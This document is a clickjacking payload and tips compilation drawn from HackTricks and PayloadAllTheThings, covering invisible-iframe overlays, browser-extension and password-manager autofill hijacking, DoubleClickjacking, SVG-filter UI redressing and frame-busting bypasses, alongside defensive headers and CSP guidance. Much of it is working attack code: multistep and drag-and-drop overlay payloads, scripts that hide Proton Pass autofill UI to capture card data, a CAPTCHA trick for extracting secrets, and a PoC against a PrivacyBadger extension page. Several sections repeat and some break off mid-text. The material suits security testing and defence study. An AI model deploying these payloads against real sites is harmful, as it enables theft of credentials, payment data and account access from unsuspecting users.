# Clickjacking — Tips

66 tips, payloads and methodology notes.

## Basic Information

This page is going to abuse a ClickJacking vulnerability in a Browser extension.\ If you don't know what ClickJacking is check: Extensions contain a **`manifest.json`** file whose `web_accessible_resources` field declares packaged files that matching web origins or extensions may request. Resources are available at `chrome-extension://[PACKAGE ID]/[PATH]`, can be addressed with `runtime.getURL()`, and are served with CORS headers. In Manifest V3, declarations can restrict access with `matches`, `extension_ids`, and dynamic URLs. Declaring a resource web-accessible does not itself grant that file extra privileges. The risk appears when an exposed HTML page or script already has privileged extension functionality or can message privileged extension components: an attacker-controlled page may embed or navigate to it and induce unintended user interaction. Depending on the exposed page's own scripts and message handlers, successful clickjacking may therefore cause it to: - change extension state; - load additional packaged or remote resources; or - invoke privileged browser/extension actions exposed through its background or service-worker message path. These capabilities must be …

> Source: HackTricks

---

## DOM-based Extension Clickjacking (Password Manager Autofill UIs)

Classic extension clickjacking abuses misconfigured `web_accessible_resources` to iframe privileged HTML and drive user clicks. A newer class, DOM-based extension clickjacking, targets the autofill dropdowns injected by password managers directly into the page DOM and uses CSS/DOM tricks to hide or occlude them while keeping them clickable. One coerced click can select a stored item and fill attacker-controlled inputs with sensitive data.

> Source: HackTricks

---

## Extension developer mitigations

- Render autofill UI in the Top Layer (Popover API) or otherwise ensure it sits above page stacking; avoid being covered by page-controlled overlays. - Resist CSS tampering: prefer Closed Shadow DOM and monitor with `MutationObserver` for suspicious style changes on UI roots. - Detect hostile overlays before filling: enumerate other top-layer/popover elements, temporarily disable `pointer-events:none`, and use `elementsFromPoint()` to detect occlusion; close UI if overlays exist. - Detect suspicious `<body>`/`<html>` opacity or style changes both pre- and post-render. - For iframe-based issues: scope MV3 `web_accessible_resources` `matches` narrowly and avoid exposing HTML UIs; for unavoidable HTML, serve `X-Frame-Options: DENY` or `Content-Security-Policy: frame-ancestors 'none'`.

> Source: HackTricks

---

## How to hide the autofill UI

- Extension element - Root element opacity (generic): ```js // Reduce or nullify opacity of the extension root // Works when the root element is attached in the page DOM const root = document.querySelector('protonpass-root') if (root) root.style.opacity = 0 ``` - Child inside open ShadowRoot (dynamic tag, hide internal iframe): ```js // Find dynamic root like <protonpass-root-xyz> and hide its child iframe const root = Array.from(document.querySelectorAll('*')) .find(el => el.tagName.toLowerCase().startsWith('protonpass-root-')) if (root?.shadowRoot) { const frame = root.shadowRoot.querySelector('iframe') if (frame) frame.style.cssText += 'opacity:0 !important;' } ``` - Parent element - BODY/HTML opacity tricks to make extension UI invisible while page looks normal (e.g., screenshot background): ```js // Hide full page, then reveal a tiny amount to keep clicks working document.body.style.opacity = 0 // Optional: Show a screenshot/lookalike to avoid a blank screen // document.documentElement.style.backgroundImage = 'url(website.png)' // Inject a credit-card form and focus to trigger dropdown /* create #cardform with #cardnumber, #expiry, #cvc */ …
```

> Source: HackTricks

---

## Impact and scenarios

- Attacker-controlled site: one coerced click can exfiltrate credit card data (number/expiry/CVC) and personal info (name, email, phone, address, DOB) that aren’t domain-scoped. - Trusted site with XSS/subdomain takeover/cache poisoning: multi-click theft of credentials (username/password) and TOTP, because many managers autofill across related subdomains/parent domains (e.g., `*.example.com`). - Passkeys: if the RP doesn’t bind WebAuthn challenges to the session, XSS can intercept the signed assertion; DOM-based clickjacking hides the passkey prompt to elicit the user’s confirming click.

> Source: HackTricks

---

## Limitations

- Requires at least one user click and decent pixel alignment (realistic overlays make clicks easy to solicit). - Auto-lock/logout reduces windows of exploitation; some managers still autofill while “locked”.

> Source: HackTricks

---

## Positioning the victim click

- Fixed placement: position the hidden dropdown under a believable control such as “Accept cookies”, “Close”, or a CAPTCHA checkbox. - Follow-mouse: move the focused input under the cursor so the dropdown tracks it; refocus periodically so a single click anywhere selects an item:

```js
const f = document.getElementById('name') document.addEventListener('mousemove', e => { personalform.style = `top:${e.pageY-50}px;left:${e.pageX-100}px;position:absolute;` // some managers hide the dropdown if focus is lost; refocus slowly setTimeout(() => f.focus(), 100) })
```

> Source: HackTricks

---

## Threat model

- Attacker controls a webpage (or achieves XSS/subdomain takeover/cache poisoning on a related domain). - Victim has a password manager extension installed and unlocked (some autofill even when nominally locked). - At least one user click is induced (overlayed cookie banners, dialogs, CAPTCHAs, games, etc.).

> Source: HackTricks

---

## Metamask Example

A [**blog post about a ClickJacking in metamask can be found here**](https://slowmist.medium.com/metamask-clickjacking-vulnerability-analysis-f3e7c22ff4d9). In this case, Metamask fixed the vulnerability by checking that the protocol used to access it was **`https:`** or **`http:`** (not **`chrome:`** for example): <figure><img src="../../images/image (21).png" alt=""><figcaption></figcaption></figure> **Another ClickJacking fixed** in the Metamask extension was that users were able to **Click to whitelist** when a page was suspicious of being phishing because of `“web_accessible_resources”: [“inpage.js”, “phishing.html”]`. As that page was vulnerable to Clickjacking, an attacker could abuse it showing something normal to make the victim click to whitelist it without noticing, and then going back to the phishing page which will be whitelisted.

> Source: HackTricks

---

## PrivacyBadger Example

In the extension PrivacyBadger, a vulnerability was identified related to the `skin/` directory being declared as `web_accessible_resources` in the following manner (Check the original [blog post](https://blog.lizzie.io/clickjacking-privacy-badger.html)):

```json
"web_accessible_resources": [ "skin/*", "icons/*" ]
```

This configuration led to a potential security issue. Specifically, the `skin/popup.html` file, which is rendered upon interaction with the PrivacyBadger icon in the browser, could be embedded within an `iframe`. This embedding could be exploited to deceive users into inadvertently clicking on "Disable PrivacyBadger for this Website". Such an action would compromise the user's privacy by disabling the PrivacyBadger protection and potentially subjecting the user to increased tracking. A visual demonstration of this exploit can be viewed in a ClickJacking video example provided at [**https://blog.lizzie.io/clickjacking-privacy-badger/badger-fade.webm**](https://blog.lizzie.io/clickjacking-privacy-badger/badger-fade.webm). To address this vulnerability, a straightforward solution was implemented: the removal of `/skin/*` from the list of `web_accessible_resources`. This …

> Source: HackTricks

---

## PoC

```html
<style> iframe { width: 430px; height: 300px; opacity: 0.01; float: top; position: absolute; } #stuff { float: top; position: absolute; } button { float: top; position: absolute; top: 168px; left: 100px; } </style> <h1>Click the button</h1> <button id="button">click me</button> <iframe src="chrome-extension://ablpimhddhnaldgkfbpafchflffallca/skin/popup.html"> </iframe>
```

> Source: HackTricks

---

## Steam Inventory Helper Example

Check the following page to check how a **XSS** in a browser extension was chained with a **ClickJacking** vulnerability:

> Source: HackTricks

---

## Client-Side Defenses

Scripts executed on the client side can perform actions to prevent Clickjacking: - Ensuring the application window is the main or top window. - Making all frames visible. - Preventing clicks on invisible frames. - Detecting and alerting users to potential Clickjacking attempts. However, these frame-busting scripts may be circumvented: - **Browsers' Security Settings:** Some browsers might block these scripts based on their security settings or lack of JavaScript support. - **HTML5 iframe `sandbox` Attribute:** An attacker can neutralize frame buster scripts by setting the `sandbox` attribute with `allow-forms` or `allow-scripts` values without `allow-top-navigation`. This prevents the iframe from verifying if it is the top window, e.g.,

```html
<iframe id="victim_website" src="https://victim-website.com" sandbox="allow-forms allow-scripts"></iframe>
```

The `allow-forms` and `allow-scripts` values enable actions within the iframe while disabling top-level navigation. To ensure the intended functionality of the targeted site, additional permissions like `allow-same-origin` and `allow-modals` might be necessary, depending on the attack type. Browser console messages can guide which …

> Source: HackTricks

---

## Content Security Policy (CSP) with `child-src` and `frame-src`

**Content Security Policy (CSP)** is a security measure that helps in preventing Clickjacking and other code injection attacks by specifying which sources the browser should allow to load content.

> Source: HackTricks

---

## Employing Anti-CSRF Tokens

- **Token Validation:** Use anti-CSRF tokens in web applications to ensure that state-changing requests are made intentionally by the user and not through a Clickjacked page.

> Source: HackTricks

---

## JavaScript Frame-Breaking Scripts

Although not completely foolproof, JavaScript-based frame-busting scripts can be used to prevent a web page from being framed. Example:

```javascript
if (top !== self) { top.location = self.location }
```

> Source: HackTricks

---

## `child-src` Directive

- Introduced in CSP level 2 to set valid sources for web workers and frames. - Acts as a fallback for frame-src and worker-src.

```
Content-Security-Policy: child-src 'self' https://trusted-website.com;
```

This policy allows frames and workers from the same origin (self) and https://trusted-website.com. **Usage Notes:** - Deprecation: child-src is being phased out in favor of frame-src and worker-src. - Fallback Behavior: If frame-src is absent, child-src is used as a fallback for frames. If both are absent, default-src is used. - Strict Source Definition: Include only trusted sources in the directives to prevent exploitation.

> Source: HackTricks

---

## `frame-src` Directive

- Defines valid sources for frames. - More specific than the `default-src` directive.

```
Content-Security-Policy: frame-src 'self' https://trusted-website.com;
```

This policy allows frames from the same origin (self) and https://trusted-website.com.

> Source: HackTricks

---

## Content Security Policy (CSP) frame-ancestors directive

**`frame-ancestors` directive in CSP** is the advised method for Clickjacking protection: - `frame-ancestors 'none'` - Similar to `X-Frame-Options: deny`. - `frame-ancestors 'self'` - Similar to `X-Frame-Options: sameorigin`. - `frame-ancestors trusted.com` - Similar to `X-Frame-Options: allow-from`. For instance, the following CSP only allows framing from the same domain: `Content-Security-Policy: frame-ancestors 'self';` Further details and complex examples can be found in the [frame-ancestors CSP documentation](https://w3c.github.io/webappsec-csp/document/#directive-frame-ancestors) and [Mozilla's CSP frame-ancestors documentation](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors).

> Source: HackTricks

---

## X-Frame-Options

The **`X-Frame-Options` HTTP response header** informs browsers about the legitimacy of rendering a page in a `<frame>` or `<iframe>`, helping to prevent Clickjacking: - `X-Frame-Options: deny` - No domain can frame the content. - `X-Frame-Options: sameorigin` - Only the current site can frame the content. - `X-Frame-Options: allow-from https://trusted.com` - Only the specified 'uri' can frame the page. - Note the limitations: if the browser doesn't support this directive, it might not work. Some browsers prefer the CSP frame-ancestors directive.

> Source: HackTricks

---

## What is Clickjacking

In a clickjacking attack, a **user** is **tricked** into **clicking** an **element** on a webpage that is either **invisible** or disguised as a different element. This manipulation can lead to unintended consequences for the user, such as the downloading of malware, redirection to malicious web pages, provision of credentials or sensitive information, money transfers, or the online purchasing of products.

> Source: HackTricks

---

## Basic Payload

```css
<style> iframe { position:relative; width: 500px; height: 700px; opacity: 0.1; z-index: 2; } div { position:absolute; top:470px; left:60px; z-index: 1; } </style> Click me <iframe src="https://vulnerable.com/email?email=asd@asd.asd"></iframe>
```

> Source: HackTricks

---

## Browser extensions: DOM-based autofill clickjacking

Aside from iframing victim pages, attackers can target browser extension UI elements that are injected into the page. Password managers render autofill dropdowns near focused inputs; by focusing an attacker-controlled field and hiding/occluding the extension’s dropdown (opacity/overlay/top-layer tricks), a coerced user click can select a stored item and fill sensitive data into attacker-controlled inputs. This variant requires no iframe exposure and works entirely via DOM/CSS manipulation. A real-world case: Dashlane disclosed a passkey dialog clickjacking issue (Aug 2025) where **XSS on the relying-party domain** allowed an attacker to overlay HTML over the extension’s passkey dialog. A click on the attacker’s element would proceed with the legitimate passkey login (the passkey itself isn’t exposed), effectively turning a UI-redress into account access if the RP is already vulnerable to script injection. - For concrete techniques and PoCs see:

> Source: HackTricks

---

## DoubleClickjacking

DoubleClickjacking asks the victim to double-click an attacker-controlled button, then uses the timing gap between `mousedown` and `click` to place the target page under the pointer so the second click lands on a legitimate target control. An example could be seen in this video: [https://www.youtube.com/watch?v=4rGvRRMrD18](https://www.youtube.com/watch?v=4rGvRRMrD18) A code example can be found in [this page](https://www.paulosyibelo.com/2024/12/doubleclickjacking-what.html). > [!WARNING] > This technique allows to trick the user to click on 1 place in the victim page bypassing every protection against clickjacking. So the attacker needs to find **sensitive actions that can be done with just 1 click, like OAuth prompts accepting permissions**.

> Source: HackTricks

---

## Popup-based DoubleClickjacking (no iframes)

Some PoCs abandon iframes entirely and keep a **background popup** aligned under the cursor. The attacker page tracks `mousemove` and uses a small popup (`window.open`) that is moved with `moveTo()` while it is **same-origin**; once aligned, it is redirected back to the **target origin** so the next click lands on the real button. Because cross‑origin `moveTo()` is blocked, the popup is briefly navigated to an attacker origin for repositioning, then `location`/`history.back()` returns to the target. To surface the target at click time, the attacker can re‑open the popup **with the same window name** to bring it to the foreground without changing the URL.

```html
<script> let w; onclick = () => { if (!w) w = window.open('/shim', 'pj', 'width=360,height=240'); onmousemove = e => { try { w.moveTo(e.screenX, e.screenY); } catch {} }; // When ready, refocus the already-loaded popup window.open('', 'pj'); }; </script>
```

> Source: HackTricks

---

## Drag\&Drop + Click payload

```css
<html> <head> <style> #payload{ position: absolute; top: 20px; } iframe{ width: 1000px; height: 675px; border: none; } .xss{ position: fixed; background: #F00; } </style> </head> <body> . 1. Click and press delete button 3.Click me <iframe sandbox="allow-modals allow-popups allow-forms allow-same-origin allow-scripts" style="opacity:0.3"src="https://target.com/panel/administration/profile/"></iframe> <h3>2.DRAG ME TO THE RED BOX</h3> </body> </html>
```

> Source: HackTricks

---

## Multistep Payload

```css
<style> iframe { position:relative; width: 500px; height: 500px; opacity: 0.1; z-index: 2; } .firstClick, .secondClick { position:absolute; top:330px; left:60px; z-index: 1; } .secondClick { left:210px; } </style> Click me first Click me next <iframe src="https://vulnerable.net/account"></iframe>
```

> Source: HackTricks

---

## Populate form with Drag\&Drop

If a victim must **fill a form** with attacker-chosen data, a drag-and-drop interaction can write controlled text into the framed form without asking the victim to type it directly.

> Source: HackTricks

---

## Prepopulate forms trick

Sometimes it is possible to **prepopulate form fields with query parameters when loading a page**. An attacker may combine this behavior with clickjacking so the victim only has to press the submit button.

> Source: HackTricks

---

## SVG Filters / Cross-Origin Iframe UI Redressing

Modern Chromium/WebKit/Gecko builds let CSS `filter:url(#id)` be applied to cross-origin iframes. The iframe’s rasterized pixels are exposed to the SVG filter graph as `SourceGraphic`, so primitives such as `feDisplacementMap`, `feBlend`, `feComposite`, `feColorMatrix`, `feTile`, `feMorphology`, etc. can arbitrarily warp the victim UI before the user sees it, even though the attacker never touches the DOM. A simple Liquid-Glass style filter looks like:

```html
<iframe src="https://victim.example" style="filter:url(#displacementFilter4)"></iframe>
```

* Useful primitives: `feImage` loads attacker bitmaps (e.g., overlays, displacement maps); `feFlood` builds constant-color mattes; `feOffset/feGaussianBlur` refine highlights; `feDisplacementMap` refracts/warps text; `feComposite operator="arithmetic"` implements arbitrary per-channel math (`r = k1*i1*i2 + k2*i1 + k3*i2 + k4`), which is enough for contrast boosting, masking, and AND/OR operations; `feTile` crops and replicates pixel probes; `feMorphology` grows/shrinks strokes; `feColorMatrix` moves luma into alpha to build precise masks.

> Source: HackTricks

---

## Distorting secrets into CAPTCHA-style prompts

If a framable endpoint renders secrets (tokens, reset codes, API keys), the attacker can distort them so they resemble a CAPTCHA and coerce manual transcription:

```html
<svg width="0" height="0"> <filter id="captchaFilter"> <feTurbulence type="turbulence" baseFrequency="0.03" numOctaves="4" result="noise" /> <feDisplacementMap in="SourceGraphic" in2="noise" scale="6" xChannelSelector="R" yChannelSelector="G" /> </filter> </svg> <iframe src="https://victim" style="filter:url(#captchaFilter)"></iframe> <input pattern="^6c79 ?7261 ?706f ?6e79$" required>
```

The distorted pixels fool the user into “solving” the captcha inside the attacker-controlled `<input>` whose `pattern` enforces the real victim secret.

> Source: HackTricks

---

## Pixel probes, logic and state machines

By cropping a 2–4 px region with `feTile` and tiling it to `100%` of the viewport, the attacker transforms the sampled color into a full-frame texture that can be thresholded into a boolean mask:

```html
<filter id="pixelProbe"> <feTile x="313" y="141" width="4" height="4" /> <feTile x="0" y="0" width="100%" height="100%" result="probe" /> <feComposite in="probe" operator="arithmetic" k2="120" k4="-1" /> <feColorMatrix type="matrix" values="0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0" result="mask" /> <feGaussianBlur in="SourceGraphic" stdDeviation="2" /> <feComposite operator="in" in2="mask" /> <feBlend in2="SourceGraphic" /> </filter>
```

For arbitrary colors, a `feFlood` reference (e.g., `#0B57D0`) plus `feBlend mode="difference"` and another arithmetic composite (`k2≈100`, `k4` as tolerance) outputs white only when the sampled pixel matches the target shade. Feeding these masks into `feComposite` with tuned `k1..k4` yields logic gates: `AND` via `k1=1`, `OR` via `k2=k3=1`, `XOR` via `feBlend mode="difference"`, `NOT` via blending against white. Chaining gates makes a full adder inside the filter graph, proving the pipeline is functionally complete. Attackers can therefore read UI …

> Source: HackTricks

---

## Sandboxed iframe Basic Auth dialog (no allow-popups)

A sandboxed iframe without `allow-popups` can still surface a browser-controlled **HTTP Basic Authentication modal** when a load returns `401` with `WWW-Authenticate`. The dialog is spawned by the browser’s networking/auth layer (not JS `alert/prompt/confirm`), so popup restrictions in the sandbox do **not** suppress it. If you can script the iframe (e.g., `sandbox="allow-scripts"`) you can navigate it to any endpoint issuing a Basic Auth challenge:

```html
<iframe id="basic" sandbox="allow-scripts"></iframe> <script> basic.src = "https://httpbin.org/basic-auth/user/pass" </script>
```

Once the response arrives, the browser prompts for credentials even though popups are disallowed. Framing a trusted origin with this trick enables UI redress/phishing: unexpected modal prompts inside a "sandboxed" widget can confuse users or trigger password managers to offer stored credentials.

> Source: HackTricks

---

## XSS + Clickjacking

If you have identified an **XSS attack that requires a user to click** on some element to **trigger** the XSS and the page is **vulnerable to clickjacking**, you could abuse it to trick the user into clicking the button/link.\ Example:\ You found a **self XSS** in some private details of the account (details that **only you can set and read**). The page with the **form** to set these details is **vulnerable** to **Clickjacking** and you can **prepopulate** the **form** with the GET parameters.\ An attacker could prepare a **Clickjacking** attack to that page **prepopulating** the **form** with the **XSS payload** and **tricking** the **user** into **Submit** the form. So, **when the form is submitted** and the values are modified, the **user will execute the XSS**.

> Source: HackTricks

---

## Clickjacking

> Clickjacking is a type of web security vulnerability where a malicious website tricks a user into clicking on something different from what the user perceives, potentially causing the user to perform unintended actions without their knowledge or consent. Users are tricked into performing all sorts of unintended actions as such as typing in the password, clicking on ‘Delete my account' button, liking a post, deleting a post, commenting on a blog. In other words all the actions that a normal user can do on a legitimate website can be done using clickjacking.

> Source: PayloadAllTheThings

---

## Button/Form Hijacking

Button/Form Hijacking is a Clickjacking technique where attackers trick users into interacting with invisible or hidden buttons/forms, leading to unintended actions on a legitimate website. By overlaying deceptive elements on top of visible buttons or forms, attackers can manipulate user interactions to perform malicious actions without the user's knowledge. * **How Button/Form Hijacking Works:** * Visible Interface: The attacker presents a visible button or form to the user, encouraging them to click or interact with it. ```html <button onclick="submitForm()">Click me</button> ``` * Invisible Overlay: The attacker overlays this visible button or form with an invisible or transparent element that contains a malicious action, such as submitting a hidden form. ```html <form action="malicious-site" method="POST" id="hidden-form" style="display: none;"> </form> ``` * Deceptive Interaction: When the user clicks the visible button, they are unknowingly interacting with the hidden form due to the invisible overlay. The form is submitted, potentially causing unauthorized actions or data leakage. ```html <button onclick="submitForm()">Click me</button> <form action="legitimate-site" …
```

> Source: PayloadAllTheThings

---

## Execution Methods

* Creating Hidden Form: The attacker creates a hidden form containing malicious input fields, targeting a vulnerable action on the victim's website. This form remains invisible to the user.

```html
<form action="malicious-site" method="POST" id="hidden-form" style="display: none;"> <input type="hidden" name="username" value="attacker"> <input type="hidden" name="action" value="transfer-funds"> </form>
```

* Overlaying Visible Element: The attacker overlays a visible element (button or form) on their malicious page, encouraging users to interact with it. When the user clicks the visible element, they unknowingly trigger the hidden form's submission.

```js
function submitForm() { document.getElementById('hidden-form').submit(); }
```

> Source: PayloadAllTheThings

---

## Invisible Frames

Invisible Frames is a Clickjacking technique where attackers use hidden iframes to trick users into interacting with content from another website unknowingly. These iframes are made invisible by setting their dimensions to zero (height: 0; width: 0;) and removing their borders (border: none;). The content inside these invisible frames can be malicious, such as phishing forms, malware downloads, or any other harmful actions. * **How Invisible Frames Work:** * Hidden IFrame Creation: The attacker includes an `<iframe>` element in a webpage, setting its dimensions to zero and removing its border, making it invisible to the user.

```html
<iframe src="malicious-site" style="opacity: 0; height: 0; width: 0; border: none;"></iframe>
```

* Loading Malicious Content: The src attribute of the iframe points to a malicious website or resource controlled by the attacker. This content is loaded silently without the user's knowledge because the iframe is invisible. * User Interaction: The attacker overlays enticing elements on top of the invisible iframe, making it seem like the user is interacting with the visible interface. For instance, the attacker might position a transparent button over …

> Source: PayloadAllTheThings

---

## UI Redressing

UI Redressing is a Clickjacking technique where an attacker overlays a transparent UI element on top of a legitimate website or application. The transparent UI element contains malicious content or actions that are visually hidden from the user. By manipulating the transparency and positioning of elements, the attacker can trick the user into interacting with the hidden content, believing they are interacting with the visible interface. * **How UI Redressing Works:** * Overlaying Transparent Element: The attacker creates a transparent HTML element (usually a ``) that covers the entire visible area of a legitimate website. This element is made transparent using CSS properties like `opacity: 0;`. * Positioning and Layering: By setting the CSS properties such as `position: absolute; top: 0; left: 0;`, the transparent element is positioned to cover the entire viewport. Since it's transparent, the user doesn't see it. * Misleading User Interaction: The attacker places deceptive elements within the transparent container, such as fake buttons, links, or forms. These elements perform actions when clicked, but the user is unaware of their presence due to the overlaying transparent UI …

> Source: PayloadAllTheThings

---

## OnBeforeUnload Event

* The `onBeforeUnload` event could be used to evade frame busting code. This event is called when the frame busting code wants to destroy the iframe by loading the URL in the whole web page and not only in the iframe. The handler function returns a string that is prompted to the user asking confirm if he wants to leave the page. When this string is displayed to the user is likely to cancel the navigation, defeating target's frame busting attempt. * The attacker can use this attack by registering an unload event on the top page using the following example code: ```html <h1>www.fictitious.site</h1> <script> window.onbeforeunload = function() { return " Do you want to leave fictitious.site?"; } </script> <iframe src="http://target site"> ``` * The previous technique requires the user interaction but, the same result, can be achieved without prompting the user. To do this the attacker have to automatically cancel the incoming navigation request in an onBeforeUnload event handler by repeatedly submitting (for example every millisecond) a navigation request to a web page that responds with a _"HTTP/1.1 204 No Content"_ header. 204 page: ```php <?php header("HTTP/1.1 204 No Content"); ?> …
```

> Source: PayloadAllTheThings

---

## Content Security Policy (CSP)

Use CSP to control the sources from which content can be loaded on your website, including scripts, styles, and frames. Define a strong CSP policy to prevent unauthorized framing and loading of external resources. Example in HTML meta tag:

```html
<meta http-equiv="Content-Security-Policy" content="frame-ancestors 'self';">
```

> Source: PayloadAllTheThings

---

## Disabling JavaScript

* Since these type of client side protections relies on JavaScript frame busting code, if the victim has JavaScript disabled or it is possible for an attacker to disable JavaScript code, the web page will not have any protection mechanism against clickjacking. * There are three deactivation techniques that can be used with frames: * Restricted frames with Internet Explorer: Starting from IE6, a frame can have the "security" attribute that, if it is set to the value "restricted", ensures that JavaScript code, ActiveX controls, and re-directs to other sites do not work in the frame.

```html
<iframe src="http://target site" security="restricted"></iframe>
```

* Sandbox attribute: with HTML5 there is a new attribute called “sandbox”. It enables a set of restrictions on content loaded into the iframe. At this moment this attribute is only compatible with Chrome and Safari.

```html
<iframe src="http://target site" sandbox></iframe>
```

> Source: PayloadAllTheThings

---

## Implement X-Frame-Options Header

Implement the X-Frame-Options header with the DENY or SAMEORIGIN directive to prevent your website from being embedded within an iframe without your consent.

```apache
Header always append X-Frame-Options SAMEORIGIN
```

> Source: PayloadAllTheThings

---

## Chrome 4.0 XSSAuditor filter

It has a little different behaviour compared to IE8 XSS filter, in fact with this filter an attacker could deactivate a “script” by passing its code in a request parameter. This enables the framing page to specifically target a single snippet containing the frame busting code, leaving all the other codes intact. Attacker View:

```html
<iframe src=”http://target site/?param=if(top+!%3D+self)+%7B+top.location%3Dself.location%3B+%7D”>
```

> Source: PayloadAllTheThings

---

## IE8 XSS filter

This filter has visibility into all parameters of each request and response flowing through the web browser and it compares them to a set of regular expressions in order to look for reflected XSS attempts. When the filter identifies a possible XSS attacks; it disables all inline scripts within the page, including frame busting scripts (the same thing could be done with external scripts). For this reason an attacker could induce a false positive by inserting the beginning of the frame busting script into a request's parameters.

```html
<script> if ( top != self ) { top.location=self.location; } </script>
```

Attacker View:

```html
<iframe src=”http://target site/?param=<script>if”>
```

> Source: PayloadAllTheThings

---

## Methodology — UI Redressing

UI Redressing is a Clickjacking technique where an attacker overlays a transparent UI element on top of a legitimate website or application.
The transparent UI element contains malicious content or actions that are visually hidden from the user. By manipulating the transparency and positioning of elements,
the attacker can trick the user into interacting with the hidden content, believing they are interacting with the visible interface.

* **How UI Redressing Works:**
    * Overlaying Transparent Element: The attacker creates a transparent HTML element (usually a `<div>`) that covers the entire visible area of a legitimate website. This element is made transparent using CSS properties like `opacity: 0;`.
    * Positioning and Layering: By setting the CSS properties such as `position: absolute; top: 0; left: 0;`, the transparent element is positioned to cover the entire viewport. Since it's transparent, the user doesn't see it.
    * Misleading User Interaction: The attacker places deceptive elements within the transparent container, such as fake buttons, links, or forms. These elements perform actions when clicked, but the user is unaware of their presence due to the overlaying transparent UI element.
    * User Interaction: When the user interacts with the visible interface, they are unknowingly interacting with the hidden elements due to the transparent overlay. This interaction can lead to unintended actions or unauthorized operations.

```html
<div style="opacity: 0; position: absolute; top: 0; left: 0; height: 100%; width: 100%;">
  <a href="malicious-link">Click me</a>
</div>
```

---

## Methodology — Invisible Frames

Invisible Frames is a Clickjacking technique where attackers use hidden iframes to trick users into interacting with content from another website unknowingly.
These iframes are made invisible by setting their dimensions to zero (height: 0; width: 0;) and removing their borders (border: none;).
The content inside these invisible frames can be malicious, such as phishing forms, malware downloads, or any other harmful actions.

* **How Invisible Frames Work:**
    * Hidden IFrame Creation: The attacker includes an `<iframe>` element in a webpage, setting its dimensions to zero and removing its border, making it invisible to the user.

      ```html
      <iframe src="malicious-site" style="opacity: 0; height: 0; width: 0; border: none;"></iframe>
      ```

    * Loading Malicious Content: The src attribute of the iframe points to a malicious website or resource controlled by the attacker. This content is loaded silently without the user's knowledge because the iframe is invisible.
    * User Interaction: The attacker overlays enticing elements on top of the invisible iframe, making it seem like the user is interacting with the visible interface. For instance, the attacker might position a transparent button over the invisible iframe. When the user clicks the button, they are essentially clicking on the hidden content within the iframe.
    * Unintended Actions: Since the user is unaware of the invisible iframe, their interactions can lead to unintended actions, such as submitting forms, clicking on malicious links, or even performing financial transactions without their consent.

---

## Methodology — Button/Form Hijacking

Button/Form Hijacking is a Clickjacking technique where attackers trick users into interacting with invisible or hidden buttons/forms, leading to unintended actions on a legitimate website. By overlaying deceptive elements on top of visible buttons or forms, attackers can manipulate user interactions to perform malicious actions without the user's knowledge.

* **How Button/Form Hijacking Works:**
    * Visible Interface: The attacker presents a visible button or form to the user, encouraging them to click or interact with it.

    ```html
    <button onclick="submitForm()">Click me</button>
    ```

    * Invisible Overlay: The attacker overlays this visible button or form with an invisible or transparent element that contains a malicious action, such as submitting a hidden form.

    ```html
    <form action="malicious-site" method="POST" id="hidden-form" style="display: none;">
    <!-- Hidden form fields -->
    </form>
    ```

    * Deceptive Interaction: When the user clicks the visible button, they are unknowingly interacting with the hidden form due to the invisible overlay. The form is submitted, potentially causing unauthorized actions or data leakage.

    ```html
    <button onclick="submitForm()">Click me</button>
    <form action="legitimate-site" method="POST" id="hidden-form">
      <!-- Hidden form fields -->
    </form>
    <script>
      function submitForm() {
        document.getElementById('hidden-form').submit();
      }
    </script>
    ```

---

## Preventive Measures — Implement X-Frame-Options Header

Implement the X-Frame-Options header with the DENY or SAMEORIGIN directive to prevent your website from being embedded within an iframe without your consent.

```apache
Header always append X-Frame-Options SAMEORIGIN
```

---

## Preventive Measures — Content Security Policy (CSP)

Use CSP to control the sources from which content can be loaded on your website, including scripts, styles, and frames.
Define a strong CSP policy to prevent unauthorized framing and loading of external resources.
Example in HTML meta tag:

```html
<meta http-equiv="Content-Security-Policy" content="frame-ancestors 'self';">
```

---

## XSS Filter — Chrome 4.0 XSSAuditor filter

It has a little different behaviour compared to IE8 XSS filter, in fact with this filter an attacker could deactivate a “script” by passing its code in a request parameter. This enables the framing page to specifically target a single snippet containing the frame busting code, leaving all the other codes intact.

Attacker View:

```html
<iframe src=”http://target site/?param=if(top+!%3D+self)+%7B+top.location%3Dself.location%3B+%7D”>
```

---

## Challenge

Inspect the following code:

```html
<div style="position: absolute; opacity: 0;">
  <iframe src="https://legitimate-site.com/login" width="500" height="500"></iframe>
</div>
<button onclick="document.getElementsByTagName('iframe')[0].contentWindow.location='malicious-site.com';">Click me</button>
```

Determine the Clickjacking vulnerability within this code snippet. Identify how the hidden iframe is being used to exploit the user's actions when they click the button, leading them to a malicious website.

---

## What is Clickjacking — Prepopulate forms trick

Sometimes it is possible to **prepopulate form fields with query parameters when loading a page**. An attacker may combine this behavior with clickjacking so the victim only has to press the submit button.

---

## What is Clickjacking — Populate form with Drag\&Drop

If a victim must **fill a form** with attacker-chosen data, a drag-and-drop interaction can write controlled text into the framed form without asking the victim to type it directly.

---

## What is Clickjacking — Basic Payload

```css
<style>
   iframe {
       position:relative;
       width: 500px;
       height: 700px;
       opacity: 0.1;
       z-index: 2;
   }
   div {
       position:absolute;
       top:470px;
       left:60px;
       z-index: 1;
   }
</style>
<div>Click me</div>
<iframe src="https://vulnerable.com/email?email=asd@asd.asd"></iframe>
```

---

## What is Clickjacking — Multistep Payload

```css
<style>
   iframe {
       position:relative;
       width: 500px;
       height: 500px;
       opacity: 0.1;
       z-index: 2;
   }
   .firstClick, .secondClick {
       position:absolute;
       top:330px;
       left:60px;
       z-index: 1;
   }
   .secondClick {
       left:210px;
   }
</style>
<div class="firstClick">Click me first</div>
<div class="secondClick">Click me next</div>
<iframe src="https://vulnerable.net/account"></iframe>
```

---

## What is Clickjacking — Drag\&Drop + Click payload

```css
<html>
<head>
<style>
#payload{
position: absolute;
top: 20px;
}
iframe{
width: 1000px;
height: 675px;
border: none;
}
.xss{
position: fixed;
background: #F00;
}
</style>
</head>
<body>
<div style="height: 26px;width: 250px;left: 41.5%;top: 340px;" class="xss">.</div>
<div style="height: 26px;width: 50px;left: 32%;top: 327px;background: #F8F;" class="xss">1. Click and press delete button</div>
<div style="height: 30px;width: 50px;left: 60%;bottom: 40px;background: #F5F;" class="xss">3.Click me</div>
<iframe sandbox="allow-modals allow-popups allow-forms allow-same-origin allow-scripts" style="opacity:0.3"src="https://target.com/panel/administration/profile/"></iframe>
